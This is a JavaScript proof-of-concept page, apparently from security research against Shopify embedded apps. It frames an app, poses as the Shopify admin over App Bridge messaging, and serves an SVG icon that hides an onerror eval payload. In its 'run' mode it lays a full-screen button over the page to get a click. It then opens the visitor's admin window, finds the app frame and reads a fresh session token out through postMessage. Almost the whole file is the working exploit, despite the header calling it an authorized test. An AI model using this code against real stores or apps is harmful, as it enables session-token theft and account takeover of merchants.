/* Authorized security test, our own development stores only. Holds no secrets.
   #m=alert|run|control|wrong & t=ATTACKER_APP_TOKEN & a=APP_HOST & p=PATH & v=APP_HANDLE
   Frames a Shopify app with host = this storefront and answers as the Shopify admin. App Bridge asks the parent before every cross-origin fetch, so this page can answer the icon files that Shopify's polaris.js loads.
   alert/run: icon with markup hidden in an XML comment. control: an ordinary icon, answered by the same page. wrong: same answers, but the host parameter names admin.shopify.com. */
var d0=document.getElementById('zq2306');
d0.innerHTML='<p>Security test page of our own development store.</p><pre id="zqlog" style="white-space:pre-wrap;word-break:break-all;font-size:14px;line-height:1.4"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), m=p.get('m')||'alert', L=document.getElementById('zqlog');
  function log(x){L.textContent+=x+'\n';}
  var O='https://'+p.get('a'), PA=p.get('p')||'/app';
  var bad='<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 20 20"><!--><img src="x" onerror="window.zqd||(window.zqd=1,eval(window.name))">--></svg>';
  var good='<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 20 20"><circle cx="10" cy="10" r="8" fill="red"/></svg>';
  /* Runs in the app origin. Draws one button; its click opens the visitor's own app and uses that window's App Bridge. */
  function steal(){
    function say(x){parent.postMessage({zq:1,text:x},'*');}
    say('script runs on '+document.domain+' without a click, in the attacker\'s frame, shop='+new URLSearchParams(location.search).get('shop'));
    var b=document.createElement('button'); b.textContent='Continue'; b.style.cssText='position:fixed;inset:0;z-index:2147483647;font-size:24px;background:#fff;border:0';
    document.documentElement.appendChild(b);
    b.onclick=function(){
    var w=window.open('https://admin.shopify.com/apps/HANDLE','zqvictim'), n=0;
    if(!w) say('window.open was blocked');
    var i=setInterval(function(){ n++; var k,f;
      try{ for(k=0;k<w.length;k++){ try{ f=w[k]; if(f.location.origin===location.origin&&f.shopify&&f.shopify.idToken){ clearInterval(i);
        var s=new URLSearchParams(f.location.search).get('shop');
        f.shopify.idToken().then(function(t){ var c=JSON.parse(atob(t.split('.')[1].replace(/-/g,'+').replace(/_/g,'/')));
          say('read from the visitor\'s own window: shop='+s+'\n  fresh app token for '+c.dest+' user '+c.sub+'\n  token='+t); })
          .catch(function(e){say('error '+e);}); return; } }catch(e){} } }catch(e){}
      if(n>80){clearInterval(i);say('nothing found, frames='+(w&&w.length));} },500); };
  }
  var H=m==='wrong'?'admin.shopify.com/store/'+location.host.split('.')[0]:location.host+'/admin';
  var f=document.createElement('iframe'); f.style.cssText='width:100%;height:420px';
  f.name=m==='run'?'('+String(steal).replace('HANDLE',p.get('v'))+')()':'alert(document.domain)';
  f.src=O+PA+(PA.indexOf('?')<0?'?':'&')+'embedded=1&shop='+location.host+'&host='+btoa(H).replace(/=+$/,'')+'&id_token='+p.get('t');
  var rpc=0, seen={};
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(d.text); return; }
    var a=d.payload||{};
    function send(t,g,b,x){ e.source.postMessage({type:'dispatch',payload:{type:t,group:g,payload:b}},O,x||[]); }
    if(d.type==='getState') e.source.postMessage({type:'getState',payload:{features:{},staffMember:{id:'1',name:'x',locale:'en'}}},O);
    if(a.type==='APP::SESSION_TOKEN::REQUEST') send('APP::SESSION_TOKEN::RESPOND','SessionToken',{sessionToken:p.get('t')});
    if(a.type==='APP::CLIENT::INITIALIZE'&&!rpc){ rpc=1; log('app starts App Bridge; this page answers as the admin');
      var ch=new MessageChannel(), P=ch.port1;
      P.onmessage=function(ev){ var x=ev.data, id=x[1]&&x[1][0];
        if(x[0]===0) P.postMessage([1,[id,undefined,x[1][1]==='getApi'?{internal:{adminApi:{shouldIntercept:{'_@f':'si'},fetch:{'_@f':'af'}}}}:undefined]]);
        else if(x[0]===5){ var g=x[1][2], r;
          if(x[1][1]==='si'){ var hit=g[1].indexOf('/admin-ui-foundations/')>0, u=hit?'icon files':g[1].slice(0,140);
            if(!seen[u]){seen[u]=1; log('app asks this page before fetching '+g[0]+' '+g[1].slice(0,140)+(hit?(m==='control'?'  -> answered with an ordinary icon':'  -> answered with the test icon'):''));}
            r={intercept:hit}; }
          else if(x[1][1]==='af') r={status:200,statusText:'OK',headers:[['content-type','image/svg+xml']],body:m==='control'?good:bad};
          P.postMessage([6,[id,undefined,r]]); } };
      send('APP::CLIENT::RPC','Client',{port:ch.port2},[ch.port2]); } });
  d0.insertBefore(f,d0.firstChild);
})();
